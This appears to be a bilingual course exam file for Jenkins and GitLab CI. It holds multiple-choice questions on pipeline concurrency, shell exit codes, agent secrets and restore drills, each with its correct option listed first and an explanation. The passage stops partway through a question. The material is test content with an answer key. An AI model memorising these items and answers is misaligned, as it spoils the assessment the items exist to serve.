/**
 * Jenkins and GitLab CI: đề PT1. Soạn 25/12/2026 từ bài học của khoá (chương 0 tới 4), mọi lời giải mẫu chạy thật, có lượt giải độc lập không thấy đáp án.
 * Đáp án đúng viết ĐẦU TIÊN, khoaExam() xáo theo nội dung. `sai` = bài làm sai mẫu phải ra output khác, `dung` = cách đúng khác phải ra output như lời giải.
 * Seed: node scripts/academy-seed-exam.mjs --file ./content/exams/JENKINS-GITLAB-CI-PT1.mjs --apply
 */
import { khoaExam } from './_lib/khoa-exam-kit.mjs';

export default khoaExam({
 "slug": "jenkins-gitlab-ci",
 "ten": [
  "Jenkins and GitLab CI",
  "Jenkins and GitLab CI"
 ],
 "ngon": "bash",
 "may": [
  "Bash with awk, sed, grep, sort, cut and tr; no cluster and no cloud account needed",
  "Bash cùng awk, sed, grep, sort, cut, tr; không cần cụm máy hay tài khoản đám mây"
 ],
 "duoi": ".sh",
 "lenh": "bash Q1.sh",
 "loai": "PT",
 "thuTu": 1,
 "ma": "PT1",
 "tu": 0,
 "den": 4,
 "tenEn": "Jenkins Foundations, Pipelines, Agents & Secrets",
 "tenVi": "Nền tảng Jenkins, Pipeline, Agent và Bí mật",
 "moTaEn": "Covers practical troubleshooting and architecture across Chapters 0–4: Jenkins vs GitLab CI foundations, controllers and agents, declarative pipelines, Docker/Kubernetes agents, and credential handling without secret leaks. Includes two Bash operational scripting tasks on agent queue dispatch and credential/leak auditing.",
 "moTaVi": "Đánh giá kỹ năng đọc lỗi, vận hành và thiết kế pipeline từ Chương 0 đến Chương 4: nền tảng Jenkins và GitLab CI, controller và agent, declarative pipeline, agent Docker/Kubernetes, và quản lý bí mật không rò rỉ. Kèm hai bài viết script Bash thực tế về điều phối hàng đợi agent và rà soát credential/rò rỉ bí mật.",
 "cau": [
  {
   "ch": 0,
   "nguon": "jgc-0-8-bat-dau-tai-day",
   "en": "<p>Two separate Jenkins jobs, <code>labflow-api-deploy</code> and <code>labflow-web-deploy</code>, both deploy to the same staging VPS. Both Jenkinsfiles already include <code>options { disableConcurrentBuilds() }</code>, yet a build from each job still deployed at the same time and broke staging. Why did that happen, and how should you fix it?</p>",
   "vi": "<p>Hai job Jenkins riêng là <code>labflow-api-deploy</code> và <code>labflow-web-deploy</code> cùng deploy lên một VPS staging. Cả hai Jenkinsfile đã có <code>options { disableConcurrentBuilds() }</code>, nhưng một lượt của job này vẫn chạy chồng lên job kia làm hỏng staging. Vì sao và sửa thế nào?</p>",
   "pa": [
    [
     "<code>disableConcurrentBuilds()</code> only scopes to one job; wrap both deploy steps in <code>lock('deploy-staging')</code> via Lockable Resources.",
     "<code>disableConcurrentBuilds()</code> chỉ khoá trong một job; bọc bước deploy của cả hai bằng <code>lock('deploy-staging')</code> của Lockable Resources."
    ],
    [
     "<code>disableConcurrentBuilds()</code> only queues runs without blocking overlap; use <code>abortPrevious: true</code> instead.",
     "<code>disableConcurrentBuilds()</code> chỉ xếp hàng chứ không chặn chồng; đổi sang <code>abortPrevious: true</code>."
    ],
    [
     "Jenkins ignores <code>options</code> on non-Multibranch jobs; add <code>resource_group: staging</code> to both Jenkinsfiles.",
     "Jenkins bỏ qua <code>options</code> ở job thường; thêm <code>resource_group: staging</code> vào cả hai Jenkinsfile."
    ],
    [
     "<code>disableConcurrentBuilds()</code> works only when the built-in node has 1 executor; move both deploy jobs onto the built-in node so they never overlap.",
     "<code>disableConcurrentBuilds()</code> chỉ chạy khi built-in node có 1 executor; chuyển cả hai job deploy về built-in node để chúng không bao giờ chạy chồng."
    ]
   ],
   "so_dung": 1,
   "gtEn": "<code>disableConcurrentBuilds()</code> only prevents concurrent builds within a single job (or a single branch in Multibranch), so two distinct jobs do not block each other. Using <code>lock('deploy-staging')</code> from the Lockable Resources plugin coordinates both jobs on the same Jenkins controller. Switching to <code>abortPrevious: true</code> is both scoped to one job and dangerous mid-deploy, while <code>resource_group</code> is GitLab CI syntax.",
   "gtVi": "<code>disableConcurrentBuilds()</code> chỉ chặn hai build chạy chồng trong cùng một job (hoặc cùng một nhánh ở Multibranch), nên hai job khác nhau không hề thấy nhau. Bọc bước deploy của cả hai trong cùng <code>lock('deploy-staging')</code> của plugin Lockable Resources mới khoá chung được trên controller. Thêm <code>abortPrevious: true</code> vẫn chỉ có tác dụng trong một job lại dễ cắt ngang deploy, còn <code>resource_group</code> là cú pháp của GitLab CI."
  },
  {
   "ch": 0,
   "nguon": "jgc-0-9-bat-dau-khi-khong-co",
   "en": "<p>A teammate copies commands from a Freestyle Execute Shell box into a Declarative Jenkinsfile and adds a shebang on the first line:</p><pre><code>sh '''#!/bin/bash\nnpm test\necho \"done\"\n'''</code></pre><p>One unit test fails (<code>npm test</code> exits 1), yet the stage turns green. Why did this happen, and what fixes it?</p>",
   "vi": "<p>Đồng nghiệp chép lệnh từ ô Execute Shell của job Freestyle sang Jenkinsfile declarative và thêm dòng shebang ở ngay đầu:</p><pre><code>sh '''#!/bin/bash\nnpm test\necho \"done\"\n'''</code></pre><p>Một unit test hỏng (<code>npm test</code> thoát mã 1), nhưng stage vẫn xanh. Vì sao và sửa thế nào?</p>",
   "pa": [
    [
     "A leading <code>#!</code> disables Jenkins's default <code>-xe</code> flags, so <code>echo</code> exits 0; add <code>set -euo pipefail</code> below it.",
     "Dòng <code>#!</code> đầu tiên tắt cờ <code>-xe</code> mặc định của Jenkins nên <code>echo</code> thoát 0; thêm <code>set -euo pipefail</code> ngay dưới."
    ],
    [
     "Triple single quotes hide shell exit codes from Jenkins; switch to <code>\"\"\"</code> so errors fail the stage.",
     "Ba nháy đơn giấu mã thoát của shell với Jenkins; đổi sang <code>\"\"\"</code> để lỗi làm đỏ stage."
    ],
    [
     "Jenkins only checks the exit code of the last line when <code>npm</code> writes to stderr; redirect <code>npm test 2&gt;&amp;1</code> so Jenkins sees the test failure.",
     "Jenkins chỉ đọc mã thoát dòng cuối khi <code>npm</code> ghi ra stderr; chuyển hướng <code>npm test 2&gt;&amp;1</code> để Jenkins nhận ra test hỏng."
    ],
    [
     "<code>sh</code> ignores exit code 1 by default; pass <code>returnStatus: true</code> to fail on error.",
     "Bước <code>sh</code> bỏ qua mã thoát 1 mặc định; truyền <code>returnStatus: true</code> để tự báo đỏ."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Without a leading <code>#!</code>, Jenkins runs <code>sh</code> steps with <code>-xe</code> (trace and exit on error). Putting <code>#!/bin/bash</code> on line 1 tells Jenkins to invoke that interpreter directly without adding <code>-xe</code>, so the script keeps going and returns <code>echo</code>'s exit code 0. Adding <code>set -euo pipefail</code> makes failure behavior explicit; triple double quotes only enable Groovy interpolation, and <code>returnStatus: true</code> actually suppresses automatic failure.",
   "gtVi": "Khi không có <code>#!</code> ở dòng đầu, Jenkins tự chạy bước <code>sh</code> với cờ <code>-xe</code> (in lệnh và dừng khi lỗi). Thêm <code>#!/bin/bash</code> ở dòng 1 làm Jenkins gọi thẳng chương trình đó mà không gắn <code>-xe</code>, nên lệnh sau vẫn chạy và trả mã 0 của <code>echo</code>. Thêm <code>set -euo pipefail</code> giải quyết tận gốc; nháy kép chỉ bật nội suy Groovy, còn <code>returnStatus: true</code> lại khiến bước không tự đỏ."
  },
  {
   "ch": 0,
   "nguon": "jgc-0-1-lab",
   "en": "<p>You create <code>ci/smoke.sh</code> on Windows, commit, and push to GitLab. On the Linux Jenkins agent, <code>sh './ci/smoke.sh'</code> fails with <code>Permission denied</code>, and <code>git ls-files -s ci/smoke.sh</code> shows mode <code>100644</code>. What fixes this permanently for CI?</p>",
   "vi": "<p>Bạn tạo tệp <code>ci/smoke.sh</code> trên Windows, commit rồi push lên GitLab. Trên agent Linux của Jenkins, lệnh <code>sh './ci/smoke.sh'</code> báo <code>Permission denied</code>, còn <code>git ls-files -s ci/smoke.sh</code> hiện quyền <code>100644</code>. Cách sửa dứt điểm cho CI là gì?</p>",
   "pa": [
    [
     "Run <code>git update-index --chmod=+x ci/smoke.sh</code>, commit, and push so Git records mode <code>100755</code> in the repository.",
     "Chạy <code>git update-index --chmod=+x ci/smoke.sh</code>, commit và push để Git lưu quyền <code>100755</code> trong kho mã."
    ],
    [
     "Run <code>chmod +x ci/smoke.sh</code> locally without committing, because Git automatically syncs local filesystem permissions on the next push.",
     "Chạy <code>chmod +x ci/smoke.sh</code> tại máy mà không cần commit, vì Git tự đồng bộ quyền đĩa khi push lần tới."
    ],
    [
     "Add <code>ci/*.sh</code> to <code>.gitignore</code> so Git stops resetting script permissions to <code>100644</code> whenever the agent checks out the branch.",
     "Thêm <code>ci/*.sh</code> vào <code>.gitignore</code> để Git không đặt lại quyền tệp về <code>100644</code> mỗi lần agent checkout nhánh."
    ],
    [
     "Change the Jenkinsfile step to <code>sh 'chmod 644 ci/smoke.sh &amp;&amp; ./ci/smoke.sh'</code> so the agent sets execute rights before running.",
     "Sửa Jenkinsfile thành <code>sh 'chmod 644 ci/smoke.sh &amp;&amp; ./ci/smoke.sh'</code> để agent cấp quyền thực thi trước khi chạy."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Git tracks the executable bit in its index (<code>100755</code> vs <code>100644</code>). On Windows, filesystem permissions often do not set the execute bit in Git, so <code>git update-index --chmod=+x</code> followed by a commit and push records <code>100755</code> for every Linux CI agent. Running <code>chmod +x</code> without committing never updates the remote repo, and <code>chmod 644</code> removes execute permission rather than granting it.",
   "gtVi": "Git lưu cờ thực thi ngay trong index (<code>100755</code> thay vì <code>100644</code>). Trên Windows quyền đĩa thường không tự cập nhật vào Git, nên phải chạy <code>git update-index --chmod=+x</code> rồi commit và push để agent Linux nhận đúng <code>100755</code>. Chỉ <code>chmod +x</code> mà không commit thì kho từ xa không đổi, còn <code>chmod 644</code> là quyền đọc/ghi chứ không có quyền chạy."
  },
  {
   "ch": 0,
   "nguon": "jgc-0-2-lab",
   "en": "<p>A script <code>ci/test.sh</code> starts with:</p><pre><code>#!/usr/bin/env bash\nset -eu\nnode --test test/dat-phong.test.mjs | tee test.log</code></pre><p>A unit test fails (<code>node --test</code> exits 1), while <code>tee</code> successfully writes <code>test.log</code> and exits 0. What does CI report, and how should you fix the script?</p>",
   "vi": "<p>Tệp <code>ci/test.sh</code> bắt đầu như sau:</p><pre><code>#!/usr/bin/env bash\nset -eu\nnode --test test/dat-phong.test.mjs | tee test.log</code></pre><p>Một unit test hỏng (<code>node --test</code> thoát mã 1), còn <code>tee</code> ghi được <code>test.log</code> và thoát mã 0. Nền CI báo gì và sửa thế nào?</p>",
   "pa": [
    [
     "CI passes (exit 0) because pipes return the rightmost status (<code>tee</code>) without <code>pipefail</code>; use <code>set -euo pipefail</code>.",
     "CI báo xanh (mã 0) vì ống lệnh lấy mã của <code>tee</code> khi thiếu <code>pipefail</code>; đổi sang <code>set -euo pipefail</code>."
    ],
    [
     "CI reports red (exit 1) because <code>set -e</code> immediately aborts the pipeline whenever any command on the left side of <code>|</code> exits non-zero.",
     "CI báo đỏ (mã 1) vì <code>set -e</code> dừng ngay ống lệnh khi bất kỳ lệnh nào bên trái dấu <code>|</code> trả mã khác 0."
    ],
    [
     "CI fails (exit 1) because <code>set -u</code> forbids piping stdout into <code>tee</code> without quoting the file.",
     "CI đỏ (mã 1) vì <code>set -u</code> cấm nối stdout vào <code>tee</code> khi chưa nháy tên tệp."
    ],
    [
     "CI marks the job yellow because <code>tee</code> prints the failure text while returning exit code 0.",
     "CI báo vàng vì <code>tee</code> in dòng báo lỗi ra màn hình nhưng vẫn trả mã 0."
    ]
   ],
   "so_dung": 1,
   "gtEn": "In bash without <code>pipefail</code>, the exit status of <code>cmd1 | cmd2</code> is strictly the exit status of <code>cmd2</code> (<code>tee</code>, which returns 0), so <code>set -e</code> sees 0 and never triggers—producing a false green build. Enabling <code>set -euo pipefail</code> makes the pipeline return the non-zero status of <code>node --test</code>. Many learners assume <code>set -e</code> catches failures inside pipes, which is false without <code>pipefail</code>.",
   "gtVi": "Trong bash khi chưa bật <code>pipefail</code>, mã thoát của ống lệnh <code>a | b</code> là mã của lệnh cuối (<code>tee</code>, trả 0), nên <code>set -e</code> thấy 0 và không dừng, tạo ra build xanh giả. Bật <code>set -euo pipefail</code> buộc ống lệnh trả mã lỗi của <code>node --test</code>. Lỗi hay gặp là tưởng <code>set -e</code> tự bắt được lệnh hỏng bên trái dấu <code>|</code>."
  },
  {
   "ch": 1,
   "nguon": "jgc-1-1-neu-da-hoc-gha",
   "en": "<p>While porting a GitHub Actions workflow to a Jenkins job configured as <em>Pipeline script from SCM</em>, a developer wants a clean workspace before testing:</p><pre><code>pipeline {\n  agent { label 'linux' }\n  stages {\n    stage('Clean') {\n      steps { deleteDir() }\n    }\n    stage('Test') {\n      steps { sh './ci/test.sh' }\n    }\n  }\n}</code></pre><p>Stage <code>Test</code> fails with <code>./ci/test.sh: not found</code>. Why, and how do you fix it?</p>",
   "vi": "<p>Khi port một workflow GitHub Actions sang job Jenkins loại <em>Pipeline script from SCM</em>, một lập trình viên muốn dọn sạch workspace trước khi test:</p><pre><code>pipeline {\n  agent { label 'linux' }\n  stages {\n    stage('Clean') {\n      steps { deleteDir() }\n    }\n    stage('Test') {\n      steps { sh './ci/test.sh' }\n    }\n  }\n}</code></pre><p>Stage <code>Test</code> đỏ với lỗi <code>./ci/test.sh: not found</code>. Vì sao và sửa thế nào?</p>",
   "pa": [
    [
     "Default checkout runs before stage <code>Clean</code>, so <code>deleteDir()</code> wipes the repo; add <code>skipDefaultCheckout()</code> and call <code>checkout scm</code> after it.",
     "Checkout mặc định chạy trước <code>Clean</code> nên <code>deleteDir()</code> xoá sạch repo; bật <code>skipDefaultCheckout()</code> rồi gọi <code>checkout scm</code> sau đó."
    ],
    [
     "Each stage in a Declarative Pipeline starts on a fresh empty workspace automatically, so <code>Test</code> cannot see files checked out during <code>Clean</code> unless you use <code>stash</code>.",
     "Mỗi stage trong Declarative Pipeline tự tạo một workspace trống mới, nên <code>Test</code> không thấy mã đã checkout ở <code>Clean</code> nếu không dùng <code>stash</code>."
    ],
    [
     "<code>deleteDir()</code> deletes the agent's remote root directory and breaks the SSH remoting channel; replace it with <code>archiveArtifacts</code> before <code>Test</code>.",
     "<code>deleteDir()</code> xoá luôn thư mục gốc của agent làm đứt kết nối SSH; thay nó bằng <code>archiveArtifacts</code> trước stage <code>Test</code>."
    ],
    [
     "<code>deleteDir()</code> only removes <code>.git</code> unless the Workspace Cleanup plugin is installed; switch to <code>sh 'rm -rf .'</code> inside stage <code>Clean</code>.",
     "<code>deleteDir()</code> chỉ xoá thư mục <code>.git</code> nếu chưa cài plugin Workspace Cleanup; đổi sang <code>sh 'rm -rf .'</code> trong stage <code>Clean</code>."
    ]
   ],
   "so_dung": 1,
   "gtEn": "In Declarative Pipeline with a top-level <code>agent</code>, Jenkins automatically runs SCM checkout before entering the first stage. Calling <code>deleteDir()</code> in stage <code>Clean</code> therefore deletes the freshly checked-out code (including <code>ci/test.sh</code>). Disabling the automatic checkout via <code>options { skipDefaultCheckout() }</code> and running <code>deleteDir()</code> followed by <code>checkout scm</code> cleans stale files first, then checks out fresh code.",
   "gtVi": "Trong Declarative Pipeline có <code>agent</code> ở đầu, Jenkins mặc định checkout mã nguồn trước khi vào stage đầu tiên. Gọi <code>deleteDir()</code> ở stage <code>Clean</code> sẽ xoá sạch chính mã vừa kéo về (gồm cả <code>ci/test.sh</code>). Tắt checkout mặc định bằng <code>options { skipDefaultCheckout() }</code> rồi chạy <code>deleteDir()</code> sau đó <code>checkout scm</code> mới vừa dọn rác cũ vừa còn mã để test."
  },
  {
   "ch": 1,
   "nguon": "jgc-1-2-controller-agent",
   "en": "<p>A shared Linux agent has 2 executors. Two builds from different jobs run <code>PORT=3000 ./ci/smoke.sh</code> at the same time: Build A (healthy code) binds port 3000 first; Build B (broken code missing <code>/api/phong</code>) starts its server in the background, fails to bind port 3000, and then runs <code>curl http://127.0.0.1:3000/api/phong</code>. What happens to Build B, and what is a direct fix?</p>",
   "vi": "<p>Một agent Linux dùng chung có 2 executor. Hai build thuộc hai job khác nhau cùng chạy <code>PORT=3000 ./ci/smoke.sh</code>: Build A (mã tốt) chiếm cổng 3000 trước; Build B (mã hỏng, thiếu route <code>/api/phong</code>) bật app chạy nền nhưng không chiếm được cổng 3000 rồi gọi <code>curl http://127.0.0.1:3000/api/phong</code>. Chuyện gì xảy ra với Build B và sửa trực tiếp thế nào?</p>",
   "pa": [
    [
     "Build B hits Build A's server and falsely passes; separate ports with <code>EXECUTOR_NUMBER</code> or isolate each build in a container.",
     "Build B gọi trúng app của Build A nên xanh giả; tách cổng theo <code>EXECUTOR_NUMBER</code> hoặc chạy từng build trong container riêng."
    ],
    [
     "Jenkins gives each executor an isolated loopback network namespace, so Build B fails with <code>EADDRINUSE</code> only if someone passes <code>--network host</code>.",
     "Jenkins tự cô lập mạng loopback cho từng executor, nên Build B chỉ gặp <code>EADDRINUSE</code> nếu có người thêm cờ <code>--network host</code>."
    ],
    [
     "Adding <code>options { disableConcurrentBuilds() }</code> to both Jenkinsfiles stops Build A and Build B from ever sharing the same agent at the same time.",
     "Thêm <code>options { disableConcurrentBuilds() }</code> vào cả hai Jenkinsfile sẽ chặn Build A và Build B không bao giờ chạy cùng lúc trên agent đó."
    ],
    [
     "Build B receives a separate <code>workspace@2</code> folder, which automatically shifts its local Node server port from 3000 to 3001.",
     "Build B được cấp thư mục riêng <code>workspace@2</code>, nên máy chủ Node cục bộ của nó tự động dời cổng từ 3000 sang 3001."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Executors on the same agent have separate workspaces but share the host network stack and ports. Because Build B's background server died silently on port 3000, <code>curl</code> received 200 OK from Build A's healthy app, producing a false green smoke test. Using <code>EXECUTOR_NUMBER</code> to pick distinct ports (or running each build in its own container network) avoids the collision; <code>disableConcurrentBuilds()</code> only affects builds of the same job.",
   "gtVi": "Các executor trên cùng một agent có workspace riêng nhưng dùng chung cổng mạng của máy. Vì app chạy nền của Build B chết mà không dừng script, <code>curl</code> nhận HTTP 200 từ app của Build A nên báo xanh giả cho bản hỏng. Dùng <code>EXECUTOR_NUMBER</code> để cấp cổng riêng (hoặc chạy trong container có mạng riêng) sẽ tránh đụng cổng; còn <code>disableConcurrentBuilds()</code> không chặn được hai job khác nhau."
  },
  {
   "ch": 1,
   "nguon": "jgc-1-2-controller-agent",
   "en": "<p>An inbound WebSocket agent's secret for node <code>agent2</code> was accidentally pasted into a shared ticket. A teammate proposes deleting node <code>agent2</code> in Jenkins and immediately creating a new node with the exact same name <code>agent2</code> to invalidate the leaked secret. What actually happens?</p>",
   "vi": "<p>Secret kết nối của inbound agent (WebSocket) tên <code>agent2</code> vừa bị dán nhầm vào ticket dùng chung. Một đồng đội đề nghị xoá node <code>agent2</code> trong Jenkins rồi tạo lại ngay một node cùng tên <code>agent2</code> để vô hiệu hoá secret cũ. Điều gì thật sự xảy ra?</p>",
   "pa": [
    [
     "Same node name yields the exact same secret; delete <code>agent2</code> and create a node with a new name while keeping its labels.",
     "Tạo lại cùng tên vẫn ra đúng secret cũ; xoá <code>agent2</code> rồi tạo node tên mới và giữ nguyên nhãn (label)."
    ],
    [
     "Deleting and recreating <code>agent2</code> generates a fresh random UUID secret, so keeping the exact same node name immediately locks out anyone holding the leaked secret.",
     "Xoá rồi tạo lại <code>agent2</code> sẽ sinh một mã UUID ngẫu nhiên mới, nên giữ nguyên tên node là đủ chặn người đang cầm secret cũ."
    ],
    [
     "Switching <code>agent2</code> from WebSocket to JNLP4-connect rotates the node secret automatically.",
     "Đổi <code>agent2</code> từ WebSocket sang JNLP4-connect sẽ tự xoay secret mà không cần đổi tên."
    ],
    [
     "Revoking the admin API token used to create <code>agent2</code> invalidates the node secret immediately.",
     "Thu hồi API token của admin đã tạo <code>agent2</code> sẽ làm secret cũ mất hiệu lực ngay."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Jenkins computes an inbound agent's secret deterministically using an HMAC of the node name and the controller's secret key. Deleting and recreating <code>agent2</code> therefore yields the exact same secret, leaving the attacker able to impersonate the node. Creating a node under a brand-new name gives a new secret, and preserving the same labels ensures pipelines targeting those labels require zero edits.",
   "gtVi": "Jenkins tính secret của inbound agent bằng hàm băm có khoá (HMAC) từ tên node và khoá của controller, nên xoá đi tạo lại đúng tên <code>agent2</code> vẫn ra đúng secret cũ và kẻ đã nhặt được vẫn nối vào được. Phải tạo node với tên khác để có secret mới, còn giữ nguyên bộ label thì các Jenkinsfile không phải sửa gì."
  },
  {
   "ch": 1,
   "nguon": "jgc-1-3-jenkins-home",
   "en": "<p>You want to run a restore drill using a backup of your company's production <code>JENKINS_HOME</code> (both the main archive and the separately stored <code>master.key</code>) to confirm jobs and credentials work. What is the critical safety mistake to avoid when starting the restored Jenkins instance?</p>",
   "vi": "<p>Bạn cần diễn tập phục hồi bản sao lưu <code>JENKINS_HOME</code> của Jenkins production (gồm gói chính và <code>master.key</code> cất riêng) để kiểm tra job và credential còn dùng được không. Sai lầm an toàn nghiêm trọng nào phải tránh khi bật bản Jenkins phục hồi này?</p>",
   "pa": [
    [
     "Running it on a network that reaches live servers, since restored credentials and schedules can fire real production deploys.",
     "Bật nó trong mạng tới được máy chủ thật, vì credential và lịch cũ có thể tự chạy và deploy thật lên production."
    ],
    [
     "Including <code>master.key</code> during a drill, because booting a second controller with the same key corrupts <code>credentials.xml</code> on the live production controller.",
     "Đưa <code>master.key</code> vào khi diễn tập, vì bật controller thứ hai dùng cùng khoá sẽ làm hỏng tệp <code>credentials.xml</code> trên controller production đang chạy."
    ],
    [
     "Restoring <code>plugins/*.jpi</code> files, because Jenkins ignores them and downloads latest weekly releases.",
     "Phục hồi <code>plugins/*.jpi</code>, vì Jenkins bỏ qua chúng và tự tải bản weekly mới nhất."
    ],
    [
     "Omitting <code>workspace/</code> and <code>war/</code>, because <code>Jenkinsfile</code> jobs fail without old workspaces.",
     "Bỏ qua <code>workspace/</code> và <code>war/</code>, vì job <code>Jenkinsfile</code> không chạy được nếu thiếu workspace cũ."
    ]
   ],
   "so_dung": 1,
   "gtEn": "A restored Jenkins instance is a fully functional clone: its schedules, webhooks/polling triggers, credentials, and target hosts are all intact. If it can reach real staging or production servers, a scheduled job can fire a duplicate deploy or alter live data. Always run restore drills in an isolated environment; omitting <code>workspace/</code> and <code>war/</code> is actually recommended because they are rebuilt automatically.",
   "gtVi": "Bản phục hồi là một Jenkins hoàn chỉnh mang theo đầy đủ credential, lịch chạy, trigger và địa chỉ máy đích. Nếu nó nằm trong mạng chạm tới được hệ thống thật, job theo lịch có thể tự chạy và deploy chồng lên production. Diễn tập phục hồi luôn phải thực hiện ở môi trường cô lập; còn bỏ qua <code>workspace/</code> và <code>war/</code> mới là cách sao lưu đúng."
  },
  {
   "ch": 1,
   "nguon": "jgc-1-4-freestyle-vs-pipeline",
   "en": "<p>While converting a Freestyle Execute Shell job to Declarative Pipeline, a developer splits the shell commands into two separate <code>sh</code> steps:</p><pre><code>steps {\n  sh 'cd web &amp;&amp; export APP_ENV=staging'\n  sh 'echo \"dir=$PWD env=$APP_ENV\"'\n}</code></pre><p>What does the second <code>sh</code> step see, and how should this be fixed in Declarative Pipeline?</p>",
   "vi": "<p>Khi chuyển một ô Execute Shell của Freestyle sang Declarative Pipeline, một lập trình viên tách lệnh thành hai bước <code>sh</code> riêng:</p><pre><code>steps {\n  sh 'cd web &amp;&amp; export APP_ENV=staging'\n  sh 'echo \"dir=$PWD env=$APP_ENV\"'\n}</code></pre><p>Bước <code>sh</code> thứ hai thấy gì và sửa đúng cách trong Declarative Pipeline thế nào?</p>",
   "pa": [
    [
     "Both <code>cd</code> and <code>export</code> reset in the new shell; use <code>dir('web')</code> plus <code>environment</code>/<code>withEnv</code>, or one <code>sh</code> block.",
     "Cả <code>cd</code> và <code>export</code> mất ở shell mới; dùng <code>dir('web')</code> kèm <code>environment</code>/<code>withEnv</code>, hoặc gộp chung một bước <code>sh</code>."
    ],
    [
     "<code>export APP_ENV</code> persists to the second step within the same stage, while only <code>cd web</code> resets to the workspace root.",
     "<code>export APP_ENV</code> vẫn giữ sang bước thứ hai trong cùng một stage, chỉ có <code>cd web</code> bị đưa về lại gốc workspace."
    ],
    [
     "<code>cd web</code> persists on the agent workspace for later steps, while <code>APP_ENV</code> must be declared inside an <code>environment { }</code> block placed directly inside <code>steps { }</code>.",
     "<code>cd web</code> được giữ lại trên workspace của agent cho các bước sau, còn <code>APP_ENV</code> phải khai bằng khối <code>environment { }</code> đặt thẳng trong <code>steps { }</code>."
    ],
    [
     "Both <code>cd</code> and <code>export</code> persist as long as the pipeline declares a single top-level <code>agent { label 'linux' }</code>.",
     "Cả <code>cd</code> lẫn <code>export</code> đều sống sang bước sau miễn là pipeline khai một <code>agent { label 'linux' }</code> chung ở đầu."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Every <code>sh</code> step launches a fresh shell process, so working-directory changes (<code>cd</code>) and shell exports do not carry over to the next <code>sh</code> step even on the same agent. Use Pipeline constructs—<code>dir('web')</code> inside <code>steps</code> and <code>environment { }</code> at pipeline/stage level (not inside <code>steps</code>) or <code>withEnv</code>—or keep dependent commands inside a single <code>sh</code> script.",
   "gtVi": "Mỗi bước <code>sh</code> khởi chạy một tiến trình shell mới, nên cả thư mục hiện tại (<code>cd</code>) lẫn biến <code>export</code> đều mất sạch ở bước kế tiếp dù vẫn trên cùng một agent. Phải dùng <code>dir('web')</code> trong <code>steps</code> kết hợp <code>environment { }</code> ở cấp pipeline/stage (không đặt trong <code>steps</code>) hay <code>withEnv</code>, hoặc giữ chung trong một khối <code>sh</code>."
  },
  {
   "ch": 2,
   "nguon": "jgc-2-1-cau-truc",
   "en": "<p>You validate a Jenkinsfile against Jenkins's Declarative Linter (<code>POST /pipeline-model-converter/validate</code>) before committing, and it returns <code>Jenkinsfile successfully validated.</code> Which <strong>TWO</strong> problems can still slip past the linter and break or stall the build at runtime? (Choose TWO)</p>",
   "vi": "<p>Bạn kiểm tra Jenkinsfile bằng Declarative Linter của Jenkins (<code>POST /pipeline-model-converter/validate</code>) trước khi commit và nhận kết quả <code>Jenkinsfile successfully validated.</code> <strong>HAI</strong> loại lỗi nào dưới đây vẫn có thể lọt qua linter và làm hỏng hoặc treo build khi chạy thật? (Chọn HAI)</p>",
   "pa": [
    [
     "A misspelled agent label such as <code>agent { label 'linx' }</code> that matches no online node.",
     "Gõ sai tên nhãn agent như <code>agent { label 'linx' }</code> khiến không khớp node nào đang online."
    ],
    [
     "A shell bug inside <code>sh '''...'''</code>, such as an unquoted empty variable in <code>cd $APP_DIR</code>.",
     "Lỗi shell nằm trong chuỗi <code>sh '''...'''</code>, ví dụ biến rỗng không đặt nháy kép ở <code>cd $APP_DIR</code>."
    ],
    [
     "Omitting the required top-level <code>agent</code> section inside <code>pipeline { }</code>.",
     "Bỏ quên phần bắt buộc <code>agent</code> ở cấp ngoài cùng bên trong <code>pipeline { }</code>."
    ],
    [
     "Writing a <code>sh</code> step directly inside <code>stage('Test')</code> without wrapping it in <code>steps { }</code>.",
     "Viết bước <code>sh</code> trực tiếp trong <code>stage('Test')</code> mà quên bọc trong khối <code>steps { }</code>."
    ],
    [
     "Passing a nonexistent named parameter to a known step such as <code>sh</code>.",
     "Truyền một tên tham số không tồn tại vào một bước có sẵn như <code>sh</code>."
    ]
   ],
   "so_dung": 2,
   "gtEn": "Jenkins's declarative linter validates the pipeline skeleton, required sections (like <code>agent</code> and <code>steps</code>), and known step parameter names. However, it does not check whether a referenced agent label or credential ID exists, nor does it parse shell code inside <code>sh</code> strings. Use ShellCheck for shell scripts and run a real test build on a branch to verify labels and runtime environment.",
   "gtVi": "Linter của Jenkins soát được khung declarative, các mục bắt buộc (như <code>agent</code>, <code>steps</code>) và tên tham số sai của bước đã biết. Tuy nhiên, nó không kiểm xem nhãn agent hay credential ID có tồn tại thật không, cũng không đọc bên trong chuỗi lệnh <code>sh</code>. Cần kết hợp ShellCheck cho phần shell và chạy thử trên nhánh để kiểm nhãn và môi trường."
  },
  {
   "ch": 2,
   "nguon": "jgc-2-2-dieu-kien",
   "en": "<p>A Jenkinsfile defines <code>booleanParam(name: 'RUN_SMOKE', defaultValue: true)</code> and uses it in a stage condition:</p><pre><code>stage('Smoke') {\n  when {\n    expression { env.RUN_SMOKE }\n  }\n  steps { sh './ci/smoke.sh' }\n}</code></pre><p>You click <em>Build with Parameters</em> and uncheck <code>RUN_SMOKE</code> (setting it to <code>false</code>), yet stage <code>Smoke</code> still runs. Why?</p>",
   "vi": "<p>Một Jenkinsfile khai <code>booleanParam(name: 'RUN_SMOKE', defaultValue: true)</code> và kiểm điều kiện ở stage như sau:</p><pre><code>stage('Smoke') {\n  when {\n    expression { env.RUN_SMOKE }\n  }\n  steps { sh './ci/smoke.sh' }\n}</code></pre><p>Bạn bấm <em>Build with Parameters</em> và bỏ tích <code>RUN_SMOKE</code> (giá trị <code>false</code>), nhưng stage <code>Smoke</code> vẫn chạy. Vì sao?</p>",
   "pa": [
    [
     "<code>env</code> values are strings and <code>\"false\"</code> is truthy in Groovy; check <code>params.RUN_SMOKE</code> or <code>env.RUN_SMOKE == 'true'</code>.",
     "Biến <code>env</code> luôn là chuỗi nên <code>\"false\"</code> vẫn đúng; hãy dùng <code>params.RUN_SMOKE</code> hoặc <code>env.RUN_SMOKE == 'true'</code>."
    ],
    [
     "<code>when { expression { ... } }</code> ignores build parameters unless <code>beforeAgent true</code> is also set inside the <code>when</code> block.",
     "<code>when { expression { ... } }</code> bỏ qua mọi tham số build trừ khi khai thêm <code>beforeAgent true</code> bên trong khối <code>when</code>."
    ],
    [
     "Unchecking a <code>booleanParam</code> leaves <code>env.RUN_SMOKE</code> unset, and Jenkins treats any null expression inside <code>when</code> as <code>true</code>.",
